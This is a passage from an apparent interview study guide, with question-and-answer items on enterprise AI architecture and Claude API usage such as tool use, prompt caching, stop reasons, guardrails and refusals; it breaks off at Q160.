**Q79.** The CFO says AI spend tripled with no measurable value. Design the architecture changes that make value measurable.

<!-- answer -->
> **Answer:**
>
> - Tag every request with use case and business unit.
> - Track outcome metrics per use case (tickets resolved, hours saved).
> - Calculate cost per outcome.
> - Dashboards linking spend to value.
> - Stop or fix use cases with low value.

**Q80.** Design an architecture that supports both a 99.9% availability SLA and a third-party model provider with no SLA.

<!-- answer -->
> **Answer:**
>
> - Use **multiple providers/regions** with automatic failover.
> - Cache answers and offer degraded modes.
> - Make your own components highly available.
> - In the SLA, define availability as "the service responds" (possibly in degraded mode).

**Q81.** A merger brings in a second company with an entirely different AI stack. Design the 18-month convergence architecture.

<!-- answer -->
> **Answer:**
>
> - **Months 0–3:** inventory both stacks; put a common gateway and identity in front.
> - **Months 3–9:** choose target platform per layer; move new work there.
> - **Months 9–18:** migrate use cases; retire duplicate tools.
> - Keep governance consistent from day one.

**Q82.** Design an AI architecture for an air-gapped defense environment with no internet connectivity.

<!-- answer -->
> **Answer:**
>
> - Self-hosted open models inside the air-gapped network.
> - Local vector database and search.
> - Models and updates brought in through a secure, approved transfer process.
> - Local monitoring and evaluation.
> - Strict access controls and logging.

**Q83.** Your enterprise has 4,000 legacy business rules in a rules engine. Architect the path to an agentic system.

<!-- answer -->
> **Answer:**
>
> - Keep the rules engine for strict decisions.
> - Add AI in steps: first to explain rules and handle exceptions, then let agents call the rules engine as a **tool**.
> - Gradually replace rules only where AI is clearly better, with testing.
> - Keep audit trails.

**Q84.** Design an architecture where the same knowledge base must serve a chatbot, a search UI, and an API for partners.

<!-- answer -->
> **Answer:**
>
> - One **knowledge service** (ingestion, index, retrieval API).
> - Three front ends: chatbot, search UI, partner API.
> - Each front end has its own auth, permissions, and rate limits.
> - Partners see only content allowed for them.

**Q85.** A customer wants AI features but has no data engineering team. Design the minimum viable data architecture.

<!-- answer -->
> **Answer:**
>
> - Use managed services: cloud storage for files and a managed RAG/search service with built-in connectors.
> - Start with 1–2 data sources.
> - Simple scheduled syncs.
> - No custom pipelines at first.
> - Grow as needs grow.

**Q86.** Design the architecture for an AI system whose outputs feed a downstream system that cannot tolerate malformed data.

<!-- answer -->
> **Answer:**
>
> - Use **structured outputs** with a schema.
> - Validate every output in code.
> - Repair or retry on failure.
> - If still invalid, send to a dead-letter queue or human review — never pass bad data downstream.
> - Contract tests between systems.

**Q87.** Whiteboard an architecture where 30% of requests must go to an on-prem model for data residency and 70% to a hosted API.

<!-- answer -->
> **Answer:**
>
> - Classify each request by data residency (from user, data source, or a classifier).
> - The gateway routes 30% to the on-prem model and 70% to the hosted API.
> - Same API for both.
> - Log routing decisions.
> - Test both paths for quality.

**Q88.** The board asks for an "AI strategy." Produce the architectural view that answers them in one diagram.

<!-- answer -->
> **Answer:** One diagram with:
>
> - **Top:** business goals and top use cases.
> - **Middle:** shared AI platform (gateway, knowledge, agents, evaluation, governance).
> - **Bottom:** data sources and infrastructure.
> - **Side:** governance, security, and success metrics.
> - Arrows show how use cases use shared capabilities.

**Q89.** Design an architecture that lets non-engineers safely build and publish internal AI assistants.

<!-- answer -->
> **Answer:**
>
> - A no-code builder with templates.
> - Only approved data sources and models.
> - Built-in guardrails and logging.
> - Automatic risk checks before publishing; human review for high-risk assistants.
> - Every assistant has an owner and an expiry date.

**Q90.** A critical use case requires 200-page document reasoning. Architect it including cost and latency budgets.

<!-- answer -->
> **Answer:**
>
> - 200 pages ≈ 100K+ tokens.
> - Options: a long-context model for full-document reasoning, or map-reduce (process sections, then combine).
> - Use prompt caching if users ask several questions about the same document.
> - Budget: estimate tokens × price per question; latency might be 20–60 seconds, so use async processing with progress updates.

**Q91.** Design a system where AI-generated content must be reviewed and approved before publication, at 5,000 items/day.

<!-- answer -->
> **Answer:**
>
> - AI drafts content into a review queue.
> - Automatic checks first (brand, legal, safety) to filter issues.
> - Reviewers prioritize by risk; low-risk items get lighter review or sampling.
> - Bulk actions in the review UI.
> - Track throughput and reviewer staffing for 5,000 items/day.

**Q92.** Two business units want conflicting behavior from the same shared assistant. Resolve architecturally.

<!-- answer -->
> **Answer:**
>
> - Use **per-unit configuration**: each business unit gets its own prompt settings, data scope, and rules on top of a shared core.
> - The user's unit decides which configuration applies.
> - Shared parts stay the same; differences live in config, not code.

**Q93.** Design the architecture for an AI platform that must support models from three providers plus two open-weight models.

<!-- answer -->
> **Answer:**
>
> - One AI gateway with adapters for each provider and for self-hosted open-weight models.
> - Common request format; provider-specific options allowed.
> - Model registry with approved uses for each.
> - Evaluate all models with the same eval tools.
> - Routing rules by use case, cost, and data sensitivity.

**Q94.** Your customer's data is 80% in unstructured PDFs across 12 SharePoint tenants. Architect the ingestion layer.

<!-- answer -->
> **Answer:**
>
> - Connect to all 12 SharePoint tenants with Graph connectors.
> - Read files and permissions.
> - Parse PDFs (OCR for scanned ones), chunk by structure, embed.
> - Store tenant ID and permissions with each chunk.
> - Incremental sync with change notifications.

**Q95.** Design an architecture that supports A/B testing of models in production with statistically valid results.

<!-- answer -->
> **Answer:**
>
> - Randomly assign users to model A or B (sticky by user).
> - Log model version with every request.
> - Choose a main metric ahead of time.
> - Calculate the needed sample size.
> - Run until enough data; use statistical tests to compare.

**Q96.** A high-value use case has a 15% error rate that the business finds unacceptable. Architect the mitigation, not just the model fix.

<!-- answer -->
> **Answer:** Do not only change the model. Add layers:
>
> - Better retrieval and data quality.
> - Validation checks and business rules.
> - Confidence scoring: low-confidence cases go to humans.
> - Human review for high-impact cases.
> - Clear UX that shows sources and asks users to verify.
> - Track errors and add them to tests.

**Q97.** Design an architecture for an AI capability that must be white-labeled and deployed into 40 customer environments.

<!-- answer -->
> **Answer:**
>
> - Package everything as deployable units (containers, Helm charts, infrastructure as code).
> - Configurable branding and settings per customer.
> - Deploy in each customer's environment.
> - Central way to push updates and collect (anonymous) health metrics.
> - Strong versioning and support processes.

**Q98.** The CISO blocks all outbound traffic to model providers. Design the compliant path forward.

<!-- answer -->
> **Answer:**
>
> - Use self-hosted models inside the network, or
> - Use the cloud provider's model service through **private connectivity** (no public internet) with approved data terms.
> - Add a gateway with logging and DLP.
> - Present the security controls to the CISO for approval.

**Q99.** Design an enterprise architecture where AI agents call other teams' agents across organizational boundaries.

<!-- answer -->
> **Answer:**
>
> - Agents talk through defined APIs with schemas.
> - Strong authentication between agents.
> - Each team's agent checks permissions of the calling user and agent.
> - Treat incoming messages as data, not instructions.
> - Register agents in a central catalog.
> - Log all cross-agent calls.

**Q100.** Present a 12-month enterprise AI architecture roadmap to a skeptical CIO in five slides. What are the slides?

<!-- answer -->
> **Answer:** Five slides:
>
> 1. **Why:** business goals and the cost of doing nothing.
> 2. **Where we are:** current state and risks (shadow AI, scattered pilots).
> 3. **Target architecture:** one simple diagram of the shared platform.
> 4. **12-month roadmap:** quarterly milestones and use cases.
> 5. **Investment and returns:** budget, expected value, metrics, and governance.

---

[↑ Back to contents](#contents)

<a id="section-2"></a>

## Section 2 — Claude (Q101–Q190)

### 2.1 Foundational (Q101–Q125)

**Q101.** What are the Claude model tiers and how do you choose between them for a given workload?

<!-- answer -->
> **Answer:** Claude comes in tiers that trade speed and price against capability:
>
> - **Haiku:** fastest and cheapest. Good for classification, extraction, routing, high volume.
> - **Sonnet:** balanced. Good for most everyday chat, coding, and agent work.
> - **Opus:** very capable. Good for hard reasoning, complex agents, and important work.
> - **Fable:** the most capable (and most expensive) tier for the hardest long tasks.
>
> How to choose: start with the cheapest tier you think might work, test it on your own eval set, and move up only if quality is not good enough. Also tune the **effort** setting, which trades depth for cost within one model.

**Q102.** Explain the role of the system prompt in the Claude Messages API and how it differs from a user turn.

<!-- answer -->
> **Answer:**
>
> - The **system prompt** (the `system` field) sets the rules for the whole conversation: the role, tone, limits, and output format. It is written by the developer (operator).
> - A **user turn** (a message with `role: "user"`) is what the end user says or the data for this request.
>
> Put stable instructions in the system prompt; put the question and per-request data in user messages. Treat user content as less trusted than the system prompt.

**Q103.** What is the structure of a Messages API request, and what are the required fields?

<!-- answer -->
> **Answer:** A request is sent to `POST /v1/messages`. Required fields:
>
> - `model` — which Claude model (for example `claude-opus-5-5`).
> - `max_tokens` — the most output tokens allowed.
> - `messages` — the conversation list, each with a `role` (`user` or `assistant`) and `content`.
>
> Common optional fields: `system`, `tools`, `tool_choice`, `stop_sequences`, `stream`, `thinking`, `output_config` (effort, structured output format), and `metadata`.

**Q104.** How does Claude's tool use (function calling) work at the API level, turn by turn?

<!-- answer -->
> **Answer:**
>
> 1. You send the user message plus a list of `tools` (name, description, JSON input schema).
> 2. Claude replies with `stop_reason: "tool_use"` and one or more `tool_use` blocks (each has an `id`, `name`, and `input`).
> 3. **Your code** runs the tool(s).
> 4. You send a new `user` message with `tool_result` blocks, each linked to its `tool_use_id`.
> 5. Claude continues — it may call more tools or give the final answer (`stop_reason: "end_turn"`).
>
> The SDK's Tool Runner can run this loop for you.

**Q105.** What is the difference between `max_tokens` and the model's context window?

<!-- answer -->
> **Answer:**
>
> - **Context window:** the total amount of text (input + output) the model can handle in one request — for current models up to 1M tokens.
> - **`max_tokens`:** the most tokens Claude may **write** in this response. It is your limit on output length.
>
> Your input plus `max_tokens` must fit inside the context window. If the answer reaches `max_tokens`, it is cut off.

**Q106.** Explain stop reasons in the Messages API and how each should be handled in production code.

<!-- answer -->
> **Answer:**
>
> - `end_turn` — Claude finished normally. Use the answer.
> - `max_tokens` — the answer was cut off. Raise the limit, ask to continue, or handle the partial result.
> - `stop_sequence` — one of your stop strings was hit. Expected; process normally.
> - `tool_use` — Claude wants to call a tool. Run it and send results back.
> - `pause_turn` — a long server-tool turn was paused. Send the response back to let Claude continue.
> - `refusal` — Claude declined for safety reasons. Show a polite message, log it, and (on supported models) consider a fallback model.
>
> Always check `stop_reason` before reading the content.

**Q107.** What is extended thinking and when does it change your architecture?

<!-- answer -->
> **Answer:** Extended thinking lets Claude reason internally before answering. On current models this is **adaptive thinking** (`thinking: {type: "adaptive"}`): Claude decides how much to think, and you control depth and cost with the **effort** level (`low` to `max`). The old fixed `budget_tokens` setting is deprecated or removed on new models.
>
> Architecture changes: responses take longer (use streaming and longer timeouts), thinking tokens are billed as output, thinking blocks must be passed back unchanged in multi-turn tool loops, and you tune effort per route (low for simple chat, high for hard tasks).

**Q108.** How does prompt caching work, and what parts of a request are cacheable?

<!-- answer -->
> **Answer:** Prompt caching stores the **start (prefix)** of your prompt so later requests with the exact same prefix are cheaper and faster.
>
> - The order is **tools → system → messages**. You mark cache points with `cache_control` (up to 4 breakpoints), or use automatic caching.
> - Anything can be cached as long as it is identical: tool definitions, the system prompt, long documents, and earlier conversation turns.
> - Cache reads are much cheaper than normal input tokens; there is a minimum prefix size, and caches expire after a short time unless used.
>
> Any change in the prefix (even a timestamp) breaks the cache for everything after it. Check `usage.cache_read_input_tokens` to confirm hits.

**Q109.** What is the difference between streaming and non-streaming responses, and what events does a stream emit?

<!-- answer -->
> **Answer:**
>
> - **Non-streaming:** you wait for the full answer, then get it all at once.
> - **Streaming:** text arrives piece by piece as it is generated, so users see it sooner (and long requests avoid HTTP timeouts).
>
> Stream events in order: `message_start` → `content_block_start` → many `content_block_delta` (text or tool-input pieces) → `content_block_stop` → `message_delta` (stop reason and usage) → `message_stop`. There are also `ping` and `error` events. The SDK has helpers to collect the final message.

**Q110.** Explain the batch API and the workloads it suits.

<!-- answer -->
> **Answer:** The **Message Batches API** lets you send many requests at once and get results later (within 24 hours, usually much sooner) at about **50% lower cost**.
>
> Good for: nightly classification, bulk summarization, evaluations, data enrichment, and backfills — anything where nobody is waiting.
>
> Results come back in any order, so match them by `custom_id`.

**Q111.** What are content blocks, and why does a response contain a list rather than a string?

<!-- answer -->
> **Answer:** A response's `content` is a **list of blocks** because one answer can contain different kinds of things: `text` blocks, `tool_use` blocks, `thinking` blocks, and with citations, several text blocks each with its own sources.
>
> A list keeps each part separate and typed, so your code can handle text, tool calls, and reasoning correctly instead of parsing one long string.

**Q112.** How does Claude handle images and documents in a multimodal request?

<!-- answer -->
> **Answer:** You include images and documents as content blocks inside a user message:
>
> - **Image block:** base64 data or a URL/file ID, with its media type (PNG, JPEG, etc.).
> - **Document block:** for PDFs (base64 or Files API `file_id`) or plain text.
>
> Claude reads text and visuals (charts, tables, scanned pages). Large files use many tokens, and PDFs have page and size limits. Put files before the question in the message.

**Q113.** What is the citations feature and what problem does it solve for enterprises?

<!-- answer -->
> **Answer:** With **citations** turned on (`citations: {enabled: true}` on document blocks), Claude's answer comes back split into text blocks, and each claim includes the exact quoted source text and its location (page or character range).
>
> It solves trust and audit problems: users and reviewers can check exactly where each statement came from, which reduces unsupported answers in enterprise and regulated settings.

**Q114.** Explain the difference between `temperature` and `top_p`, and which one you'd expose to users.

<!-- answer -->
> **Answer:**
>
> - **Temperature** changes randomness overall; **top_p** limits choices to the most likely words.
>
> On the newest Claude models these sampling settings are **no longer accepted** (sending them returns an error) — you control behavior with the prompt, the **effort** level, and structured outputs instead.
>
> On older models, if you used them at all you would change only one (usually temperature), and you would not expose them to end users — keep them as an internal setting.

**Q115.** What is a tool result block and how must it be paired with a tool use block?

<!-- answer -->
> **Answer:** A `tool_result` block is what your code sends back after running a tool. It must:
>
> - Have `tool_use_id` equal to the `id` of the matching `tool_use` block.
> - Be in the **next user message**, right after the assistant message that asked for the tool.
> - Include **all** results for parallel calls in one user message.
> - Use `is_error: true` if the tool failed (do not just leave it out).
>
> Missing or mismatched pairs cause an API error.

**Q116.** How do you force Claude to use a specific tool, and when is that appropriate?

<!-- answer -->
> **Answer:** `tool_choice` options are `auto` (Claude decides), `none` (no tools), and on older models `any` (must use some tool) or `tool` (must use a named tool).
>
> On the newest models, forcing a tool (`any`/`tool`) is not supported. Instead use `auto` with a clear instruction naming the tool, `strict: true` on the tool for valid inputs, or **structured outputs** when you just need JSON back.
>
> Forcing makes sense for extraction pipelines where you always want one specific structured result.

**Q117.** What is the Claude Agent SDK and how does it differ from calling the Messages API directly?

<!-- answer -->
> **Answer:**
>
> - **Messages API:** the basic API. You send messages and get replies. For agents, **you** write the loop, define every tool, manage context, and host it.
> - **Claude Agent SDK:** Claude Code packaged as a library. It includes the full agent loop, built-in tools (read/write/edit files, bash, search, web), context management, hooks, subagents, and permissions. You give it a prompt and options.
>
> Use the Messages API for simple calls or full custom control; use the Agent SDK for a ready-made coding/file-system agent you host yourself.

**Q118.** Explain what MCP is and how it relates to Claude's tool use.

<!-- answer -->
> **Answer:** **MCP (Model Context Protocol)** is an open standard for connecting AI apps to tools and data through "MCP servers."
>
> Claude's **tool use** is the mechanism where Claude asks to call a tool. MCP is a standard way to **package and share** tools: an MCP server exposes tools, and an MCP client (like Claude Code, Claude apps, or the API's MCP connector) turns them into tools Claude can call. Build an integration once as an MCP server and reuse it everywhere.

**Q119.** What are the deployment options for Claude in an enterprise (first-party API, Bedrock, Vertex)?

<!-- answer -->
> **Answer:**
>
> - **Claude API (first-party)** from Anthropic — newest features first.
> - **Amazon Bedrock** — Claude inside AWS, with AWS IAM, VPC endpoints, and billing.
> - **Google Cloud Vertex AI** — Claude inside Google Cloud.
> - **Microsoft Foundry** — Claude in Azure.
> - Also Anthropic-operated options on cloud marketplaces.
>
> Choose based on where your data and security controls live, contracts and billing, data residency, and which features you need (feature availability can differ by platform).

**Q120.** How does token counting work, and why should you count before sending?

<!-- answer -->
> **Answer:** Tokens are the pieces of text the model reads; cost and limits are counted in tokens, not words. Images and documents also use tokens.
>
> Use the **token counting endpoint** (`/v1/messages/count_tokens`) with the same request to get the exact input count **before** sending. Why: to check you fit the context window, estimate cost, decide what to trim, and avoid failed requests. Do not use other providers' tokenizers — they count differently.

**Q121.** What is the role of the `stop_sequences` parameter?

<!-- answer -->
> **Answer:** `stop_sequences` is a list of strings. When Claude writes one of them, it stops right there and returns `stop_reason: "stop_sequence"` (the stop string itself is not included).
>
> Use it to end output at a clear marker, for example stop at `</answer>` or before a new section. It is a simple way to control where output ends.

**Q122.** Explain how Claude handles long conversations and where context management becomes your responsibility.

<!-- answer -->
> **Answer:** The API is **stateless**: every request must include the conversation history you want Claude to see. So **you** are responsible for:
>
> - Storing the history.
> - Keeping it inside the context window (trim, summarize, or use the API's compaction and context-editing features).
> - Deciding what is important to keep (key facts, decisions).
>
> Long conversations also cost more each turn, so caching and summarization matter.

**Q123.** What is the difference between Claude's behavior with XML-tagged prompts vs. unstructured prompts?

<!-- answer -->
> **Answer:** XML tags (like `<document>`, `<instructions>`, `<example>`) clearly separate parts of the prompt. Claude follows tagged prompts more reliably because it knows which text is instructions, which is data, and which is an example. It also makes it easy to ask for output in tags and parse it.
>
> Unstructured prompts work for simple tasks but are more likely to mix up instructions and content, especially with long documents.

**Q124.** How do rate limits work and what headers should your client inspect?

<!-- answer -->
> **Answer:** Limits are measured in **requests per minute**, **input tokens per minute**, and **output tokens per minute**, per model and organization tier.
>
> Check response headers such as `anthropic-ratelimit-requests-remaining`, `anthropic-ratelimit-input-tokens-remaining`, `anthropic-ratelimit-output-tokens-remaining`, and their reset times. On a `429`, wait for the `retry-after` header. A `529` means the service is overloaded (retry with backoff or fail over).

**Q125.** What is a refusal, and how should an enterprise application handle one gracefully?

<!-- answer -->
> **Answer:** A **refusal** is when Claude declines a request, for example for safety reasons. On new models this can show up as `stop_reason: "refusal"` (with details about the category).
>
> Handle it gracefully:
>
> - Check `stop_reason` before using content.
> - Show the user a polite, helpful message (and a way to get help).
> - Log it for review.
> - If it blocks legitimate use, adjust the prompt/context, or use the API's fallback-model option where supported.

### 2.2 Intermediate (Q126–Q160)

**Q126.** Design a prompt-caching strategy for a RAG application with a 40,000-token static knowledge preamble.

<!-- answer -->
> **Answer:**
>
> - Put the **40,000-token preamble** in the system prompt (and stable tool definitions before it), and add a `cache_control` breakpoint at its end.
> - Put changing parts after it: retrieved chunks, history, and the user question.
> - Never put dates, user names, or IDs in the cached part.
> - Keep traffic steady (or pre-warm the cache) so it does not expire.
> - Monitor `cache_read_input_tokens`; you should see most of the 40K tokens billed as cheap cache reads.

**Q127.** When would you choose the smallest Claude model over the largest, and how would you prove the choice?

<!-- answer -->
> **Answer:** Choose the smallest model when the task is simple and high volume (classification, extraction, routing, short answers) and latency or cost matters.
>
> Prove it:
>
> - Run the same eval set on small and large models.
> - Compare accuracy, latency, and cost per task.
> - If the small model meets the quality bar, it wins. Also try the larger model at **lower effort** — sometimes it matches the quality at similar cost.

**Q128.** How do you architect a fallback chain across Claude model tiers under load?

<!-- answer -->
> **Answer:**
>
> - Default: send each request to its preferred model.
> - On `429`/`529` or timeouts: retry briefly, then fall back to another tier or the same model on another platform/region.
> - Use a circuit breaker so you stop hammering an overloaded model.
> - Test prompts on every model in the chain, and validate outputs after a fallback.
> - Log which model served each request.

**Q129.** Explain how you'd structure a system prompt for a regulated-industry assistant.

<!-- answer -->
> **Answer:** Structure it in tagged sections:
>
> - **Role and scope:** who the assistant serves and which topics it covers.
> - **Rules:** what it must never do (for example no personal investment advice), required disclaimers.
> - **Sources:** answer only from provided documents, with citations.
> - **Escalation:** when to hand over to a human.
> - **Format and tone.**
>
> Keep it clear and specific, and back it with code-level controls (filters, approvals), not prompt text alone.

**Q130.** How do you get reliable JSON out of Claude, and what do you do when it fails validation?

<!-- answer -->
> **Answer:**
>
> - Use **structured outputs** (`output_config.format` with a JSON schema) or a tool with `strict: true` so the response must match the schema.
> - Still validate in code (for example with Pydantic or Zod) for business rules.
> - If validation fails: send the error back and ask for a fix (limit retries), or route to a fallback/human.
> - Check `stop_reason` first — a `max_tokens` cut-off can produce incomplete JSON.

**Q131.** Design a tool-use loop with proper error handling, retries, and a maximum turn limit.

<!-- answer -->
> **Answer:**
>
> - Loop while `stop_reason == "tool_use"`.
> - Run each tool with a timeout; on failure return `tool_result` with `is_error: true` and a clear message.
> - Retry API errors (429/5xx) with backoff; do not blindly retry non-idempotent tools.
> - Cap the loop (for example 15 turns) and a total cost/time budget.
> - When the limit is hit, stop and return partial results with an explanation.
>
> Or use the SDK's Tool Runner, which handles the loop and gives hooks for these controls.

**Q132.** How would you use extended thinking for a complex reasoning task while controlling cost?

<!-- answer -->
> **Answer:**
>
> - Use **adaptive thinking** and set **effort** per task: `low` for simple steps, `high` for hard reasoning.
> - Only route hard requests to high effort.
> - Set a sensible `max_tokens` (and, for agent loops, a task budget where supported).
> - Use streaming so long thinking does not hit timeouts.
> - Measure accuracy vs. cost on an eval set to pick the lowest effort that meets the bar.

**Q133.** What is your approach to migrating a prompt from one Claude version to a newer one?

<!-- answer -->
> **Answer:**
>
> 1. Run your eval set on the old and new versions.
> 2. Read the migration notes (API changes like removed parameters or new defaults).
> 3. Simplify the prompt — newer models often need fewer, less forceful instructions.
> 4. Fix regressions with prompt changes.
> 5. Shadow-test or canary in production, then switch, keeping the old version for rollback.

**Q134.** How do you evaluate whether prompt caching actually saved money in your workload?

<!-- answer -->
> **Answer:**
>
> - Look at `usage` in responses: `cache_creation_input_tokens` (cache writes), `cache_read_input_tokens` (cheap reads), and `input_tokens` (uncached).
> - Calculate cost with and without caching using the price list.
> - Track cache hit rate (cache reads ÷ total input) over time.
> - Compare monthly spend before and after enabling it, at similar traffic.

**Q135.** Explain the trade-offs between running Claude via the first-party API vs. Bedrock for an AWS-native customer.

<!-- answer -->
> **Answer:**
>
> - **First-party API:** newest models and features first, Anthropic's direct support.
> - **Bedrock:** stays inside AWS — IAM, VPC endpoints, CloudTrail, AWS billing and commitments, data in their AWS setup; some new features may arrive later or differ.
>
> For an AWS-native customer, Bedrock is often easier for security and procurement. Choose first-party if they need a feature not yet on Bedrock.

**Q136.** How would you architect multi-turn conversation memory that stays inside the context budget?

<!-- answer -->
> **Answer:**
>
> - Keep the last few turns in full.
> - Summarize older turns into a short "conversation summary," keeping key facts and decisions.
> - Store long-term facts in a separate memory store and add only relevant ones.
> - Use the API's **compaction** (beta) or context editing to manage long sessions automatically.
> - Use prompt caching for the stable history prefix.

**Q137.** Design a strategy for handling documents larger than the context window.

<!-- answer -->
> **Answer:**
>
> - **Retrieval (RAG):** split the document, search for the relevant parts, and send only those.
> - **Map-reduce:** process sections separately, then combine the results.
> - **Hierarchical summaries:** summarize sections, then summarize the summaries.
>
> Pick based on the question: specific questions → RAG; "summarize everything" → map-reduce. Never silently cut the document — tell the user how it is handled.

**Q138.** How do you handle streaming responses when a downstream system needs the complete structured output?

<!-- answer -->
> **Answer:**
>
> - Stream to give the user fast feedback, but **collect** the full output before handing it to the downstream system (the SDK can return the final message).
> - Validate the complete structured output against the schema first.
> - If the UI needs progress, show partial fields, but only pass validated data downstream.

**Q139.** What is your approach to prompt versioning and rollback for Claude-based applications?

<!-- answer -->
> **Answer:**
>
> - Store each prompt version in a registry or Git, with an ID.
> - Pin a version per environment; log the version for each request.
> - Test new versions with evals, release with canaries.
> - Roll back by switching the pinned version (no code deploy).

**Q140.** How do you use Claude to evaluate Claude's own outputs without circular bias?

<!-- answer -->
> **Answer:**
>
> - Give the judge a **clear rubric** and the reference answer or source documents.
> - Use a **different model or tier** (or at least a separate prompt and context) as the judge.
> - Use pairwise comparisons with swapped order to reduce bias.
> - Validate the judge against human labels before trusting it.
> - Use exact checks (tests, schema validation) where possible instead of opinions.

**Q141.** Explain how you'd implement a guardrail layer around Claude for a customer-facing product.

<!-- answer -->
> **Answer:**
>
> - **Input layer:** authentication, rate limits, injection and abuse detection, PII redaction.
> - **Prompt layer:** clear rules in the system prompt; untrusted content marked as data.
> - **Output layer:** content safety checks, PII/secret scanning, link allowlists, groundedness checks.
> - **Action layer:** tool permissions and approvals for risky actions.
> - **Monitoring:** logging, alerts, red-team tests.

**Q142.** How would you design a system that routes between Claude and a smaller in-house model?

<!-- answer -->
> **Answer:**
>
> - A router (rules or a small classifier) sends simple, low-risk requests to the in-house model and complex ones to Claude.
> - If the in-house model's answer fails validation or has low confidence, escalate to Claude.
> - Use one internal API for both.
> - Track quality, cost, and latency per route.

**Q143.** What is your approach to reducing hallucination in a Claude-based document Q&A system?

<!-- answer -->
> **Answer:**
>
> - Good retrieval (hybrid search + reranking) so the right passages are in context.
> - Instructions: answer only from the documents; say "I don't know" if not covered.
> - Turn on **citations** so every claim is tied to a quoted source.
> - Run groundedness checks on answers.
> - Evaluate regularly with a test set including unanswerable questions.

**Q144.** How do you architect a Claude integration that must respect per-tenant rate limits?

<!-- answer -->
> **Answer:**
>
> - Track usage per tenant at your gateway (requests and tokens per minute).
> - Use a token bucket per tenant; queue or reject (with a clear 429) when a tenant is over its limit.
> - Make sure the sum of tenant limits fits your overall Claude limits; reserve capacity for important tenants.
> - Optionally use separate API keys/workspaces per tenant tier.

**Q145.** Explain how you would use the batch API to cut costs for an overnight classification workload.

<!-- answer -->
> **Answer:**
>
> - Collect the day's items and create a **Message Batch** (one request per item, each with a `custom_id`).
> - Use a cheaper model and a short, cached prompt.
> - Poll until the batch ends, then read results and match by `custom_id`.
> - Retry failed or expired items in a new batch.
>
> This costs about half of normal requests.

**Q146.** How do you handle a tool that takes 90 seconds to execute inside an agent loop?

<!-- answer -->
> **Answer:**
>
> - Do not block on it if you can avoid it: run the tool asynchronously.
> - Set a timeout longer than 90 seconds for this tool only.
> - Show the user progress ("this may take a minute").
> - If the agent runs in a durable workflow, save state and resume when the tool finishes.
> - Return a clear `is_error` result if it fails, so Claude can adapt.

**Q147.** Design an approach for citation-backed answers where every claim maps to a source.

<!-- answer -->
> **Answer:**
>
> - Send sources as document blocks with **citations enabled**, so Claude returns quoted source text with each claim.
> - Or require claims to reference source IDs and check them in code.
> - Verify each citation (the quoted text exists in the source).
> - Block or flag answers with uncited claims.

**Q148.** How do you test a Claude-based feature deterministically in CI?

<!-- answer -->
> **Answer:**
>
> - **Unit tests:** mock the API with recorded responses — fully deterministic and free.
> - **Contract tests:** check schemas, tool calls, and stop-reason handling.
> - **Eval tests:** run real calls on a small set and check **properties** (correct field values, citations present) or use pass-rate thresholds, not exact text.
> - Pin model versions and prompts during tests.

**Q149.** What is your approach when Claude's refusal behavior blocks a legitimate business use case?

<!-- answer -->
> **Answer:**
>
> - Check the request: add clear, legitimate business context in the system prompt (who the users are, why it is needed).
> - Rephrase or split the task.
> - Check the refusal category to understand why.
> - Use the fallback-model option where supported.
> - If it is still blocked, contact Anthropic support with examples; do not try to trick the model.

**Q150.** How would you architect a Claude-powered assistant that must work offline for 4 hours a day?

<!-- answer -->
> **Answer:** Claude itself needs internet access, so plan for offline hours:
>
> - Cache answers and content locally for common questions.
> - Queue requests made offline and process them when back online.
> - Use a small local model for basic offline help, if acceptable.
> - Clearly show offline status to users.

**Q151.** Explain how you'd structure few-shot examples for a classification task with 40 categories.

<!-- answer -->
> **Answer:**
>
> - Too many examples for 40 categories would be huge. Instead:
> - Give a short **description of each category** (clear definitions).
> - Add a few examples only for confusing categories.
> - Or select examples dynamically: pick the most similar examples for each input.
> - Use structured output with an enum of the 40 labels.
> - Evaluate per category and add examples where accuracy is low.

**Q152.** How do you decide between a longer prompt and a fine-tuned/distilled smaller model?

<!-- answer -->
> **Answer:**
>
> - **Longer prompt:** quick to change, no training, but costs tokens every request (caching helps).
> - **Fine-tuned/distilled small model:** cheaper per request at high volume, but takes time to train and update.
>
> Decide by volume, how stable the task is, and quality. Start with prompting + caching; consider a smaller specialized model only for very high-volume, stable tasks where the math works out.

**Q153.** What is your approach to token budget allocation across system prompt, retrieved context, history, and output?

<!-- answer -->
> **Answer:** Example budget:
>
> - System prompt + tools: fixed (cached).
> - Retrieved context: the biggest flexible share, limited to the best chunks.
> - History: recent turns full, older summarized.
> - Output: reserve enough `max_tokens` so answers are not cut.
>
> Measure real usage, and trim the lowest-priority parts first when over budget.

**Q154.** How would you implement a "show your work" audit trail for an agentic Claude workflow?

<!-- answer -->
> **Answer:**
>
> - Log each step: Claude's text, tool calls (name and inputs), tool results, and decisions.
> - Keep (summarized) thinking where available and allowed.
> - Store everything with a trace ID, model version, and prompt version.
> - Show it in a readable timeline UI.
> - Keep it in tamper-evident storage for audits.

**Q155.** Design a caching layer that combines prompt caching with a semantic response cache.

<!-- answer -->
> **Answer:**
>
> - **Semantic response cache** first: if a very similar question was answered before (same tenant/permissions), return that answer — no model call.
> - On a miss, call Claude with **prompt caching** on the stable prefix — cheaper input.
> - Store the new answer in the response cache.
> - Invalidate response-cache entries when source documents change.

**Q156.** How do you handle PII redaction before sending content to Claude without destroying answer quality?

<!-- answer -->
> **Answer:**
>
> - Replace PII with **consistent placeholders** (`<PERSON_1>`, `<ACCOUNT_1>`), so Claude still understands who is who.
> - Keep non-identifying useful details (dates, amounts, states).
> - Put real values back after the response.
> - Test answer quality with and without masking; mask only what policy requires.

**Q157.** Explain how you'd use MCP servers to standardize tool access across multiple Claude applications.

<!-- answer -->
> **Answer:**
>
> - Build each company integration once as an **MCP server** (CRM, tickets, docs).
> - All Claude apps (assistants, IDE tools, agents) connect to the same servers.
> - Put a gateway in front for auth, policy, and logging.
> - Maintain a registry of approved servers.
>
> This gives one standard way to access tools across apps.

**Q158.** What is your approach to concurrency and connection management for a high-throughput Claude service?

<!-- answer -->
> **Answer:**
>
> - Reuse one SDK client (connection pooling).
> - Use async calls for high concurrency.
> - Limit concurrency to stay within rate limits; queue extra work.
> - Use the SDK's built-in retries (with backoff) for 429/5xx.
> - Set reasonable timeouts; stream long responses.

**Q159.** How would you architect for a workload with a strict 2-second p95 latency budget?

<!-- answer -->
> **Answer:**
>
> - Use a fast model (and low effort).
> - Keep prompts short and use prompt caching.
> - Stream output; measure time to first token.
> - Limit output length.
> - Retrieve fewer chunks and run steps in parallel.
> - Cache answers for repeated questions.
> - Consider fast mode on supported models if budget allows.

**Q160.** How do you decide what belongs in the system prompt vs. retrieved context vs. a tool?

<!-- answer -->
> **Answer:**
>
